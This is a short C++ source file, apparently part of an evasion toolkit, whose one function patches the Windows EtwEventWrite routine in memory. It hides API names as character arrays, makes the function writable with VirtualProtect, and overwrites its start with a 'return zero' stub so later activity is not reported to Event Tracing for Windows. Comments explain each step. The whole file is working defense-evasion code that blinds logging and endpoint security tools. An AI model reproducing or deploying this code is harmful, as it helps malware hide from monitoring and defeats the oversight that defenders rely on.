#include <iostream>  
#include <Windows.h>  
#include "evade.h"
  
using namespace std;  
  
typedef BOOL(WINAPI* VirtualProtect_t)(LPVOID, SIZE_T, DWORD, PDWORD); //pointer for winapi 
wchar_t sKernel32W[] = { L'k', L'e', L'r', L'n', L'e', L'l', L'3', L'2', L'.', L'd', L'l', L'l', 0x0 };  // create buffer sKernel32W, fill with L"kernel32.dll"
  
void  disableETW() {  
    unsigned char sVirtualProtect[] = { 'V','i','r','t','u','a','l','P','r','o','t','e','c','t', 0x0 };  // create buffer sVirtualProtect, fill with 'VirutalProtect'
    VirtualProtect_t VirtualProtectFunction = (VirtualProtect_t)GetProcAddress(GetModuleHandleW(sKernel32W), (LPCSTR)sVirtualProtect);  // create pointer to VirtualProtect function from kernel32.dll
    DWORD oldprotect = 0;  
    unsigned char sEtwEventWrite[] = { 'E', 't', 'w', 'E', 'v', 'e', 'n', 't', 'W', 'r', 'i', 't', 'e', 0x0 }; // create buffer sEtwEventWrite, fill with 'EtwEventWrite' 
    void* pEventWrite = GetProcAddress(GetModuleHandleW(L"ntdll.dll"), (LPCSTR)sEtwEventWrite); // create pointer to EtwEventWrite function from ntdll.dll
    VirtualProtectFunction(pEventWrite, 4096, PAGE_EXECUTE_READWRITE, &oldprotect);  // make it so you can write to the EtwEventWrite function
  
#ifdef _WIN64  // if 64bit
    memcpy(pEventWrite, "\x48\x33\xc0\xc3", 4); // xor rax rax, ret -- clear return register and return
#endif  
    VirtualProtectFunction(pEventWrite, 4096, oldprotect, &oldprotect); // fix the protection settings that you disabled before 
    FlushInstructionCache(GetCurrentProcess(), pEventWrite, 4096);  // flush instruction cache so that your new EtwEventWrite function is used instead
    return;  
}  
// fyi this doesn't actually change the file for real it just modifies it in memory so that things that come after won't show up in etw.... might need to figure out some other way to do things bc other stuff relies on etw 
